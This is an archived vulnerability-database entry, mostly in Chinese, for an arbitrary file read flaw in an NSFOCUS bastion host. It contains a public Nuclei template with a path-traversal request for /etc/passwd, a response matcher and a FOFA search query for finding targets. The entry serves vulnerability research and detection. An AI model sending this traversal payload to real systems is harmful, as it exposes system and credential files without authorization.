---
title: 'nsfocus-lfi: Nsfocus - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 绿盟
product: nsfocus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nsfocus-lfi.yaml
biupoc_url: https://poc.biu.life/ti/QFDRsy8Ssvw5_ZXMa5thntR7qreWRzsNWBevUMoXr1roCiXE35pJs3y4vIwRPFh7u-lRDiGe8e_D61vbTw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nsfocus/nsfocus-lfi.yaml
- https://s4e.io/tools/nsfocus-arbitrary-file-read
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://nsfocusglobal.com/tag/arbitrary-file-read-vulnerability/
---

# nsfocus-lfi: Nsfocus - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QFDRsy8Ssvw5_ZXMa5thntR7qreWRzsNWBevUMoXr1roCiXE35pJs3y4vIwRPFh7u-lRDiGe8e_D61vbTw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nsfocus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nsfocus bastion has an Arbitrary File Read Vulnerability through '/webconf/GetFile/'.

## PoC

```yaml
id: nsfocus-lfi

info:
  name: Nsfocus - Arbitrary File Read
  author: ritikchaddha
  severity: high
  description: |
    Nsfocus bastion has an Arbitrary File Read Vulnerability through '/webconf/GetFile/'.
  reference:
    - https://forum.butian.net/article/250
  metadata:
    max-request: 2
    verified: true
    fofa-query: body="'/needUsbkey.php?username='"
  tags: nsfocus,lfi,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /user/requireLogin HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "contains(tolower(body), 'nsfocus')"
          - "status_code == 200"
        condition: and
        internal: true

  - raw:
      - |
        GET /webconf/GetFile/index?path=../../../../../../../../../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers:
      - type: dsl
        dsl:
          - "regex('root:.*:0:0:', body)"
          - "status_code == 200"
        condition: and
# digest: 4a0a004730450220605c545ecb77feb4c5b016ac57d356a1b060bb9a19ed08028f27497a14736bd3022100a9e82d3261705203ca8be9aa8eb6fd75ec660e461ff39ef76fcc276414698abd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nsfocus-lfi-nsfocus-arbitrary-file-read.yaml`](../../pocs/2025/2025_nsfocus-lfi-nsfocus-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nsfocus-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nsfocus/nsfocus-lfi.yaml
- https://s4e.io/tools/nsfocus-arbitrary-file-read
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://nsfocusglobal.com/tag/arbitrary-file-read-vulnerability/
